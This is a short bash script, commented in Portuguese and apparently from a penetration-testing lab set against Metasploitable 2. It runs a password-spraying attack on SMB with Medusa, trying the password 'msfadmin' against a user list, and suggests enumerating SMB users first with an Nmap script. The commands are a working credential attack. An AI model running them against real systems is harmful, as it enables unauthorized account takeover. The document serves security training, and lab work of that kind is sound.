#!/usr/bin/env bash
# =============================================================
# Password Spraying em SMB com Medusa
# Uso: ./smb_passwordspray.sh <IP_ALVO>
# Ambiente: laboratório controlado (Metasploitable 2)
#
# Diferença de força bruta tradicional:
#   Aqui testamos UMA senha comum contra VÁRIOS usuários,
#   reduzindo o risco de bloqueio de conta (lockout).
# =============================================================

set -euo pipefail

ALVO="${1:-192.168.56.102}"
USERS="../wordlists/users.txt"

echo "[*] Alvo:    $ALVO  (SMB / porta 445)"
echo "[*] Técnica: Password Spraying"
echo

# Testa a senha "msfadmin" contra todos os usuários da lista.
# Troque -p pela senha comum que deseja pulverizar.
medusa -h "$ALVO" -U "$USERS" -p "msfadmin" -M smbnt -t 2 -v 4

echo
echo "[*] Dica: rode o Nmap antes para enumerar usuários SMB:"
echo "    nmap --script smb-enum-users.nse -p445 $ALVO"
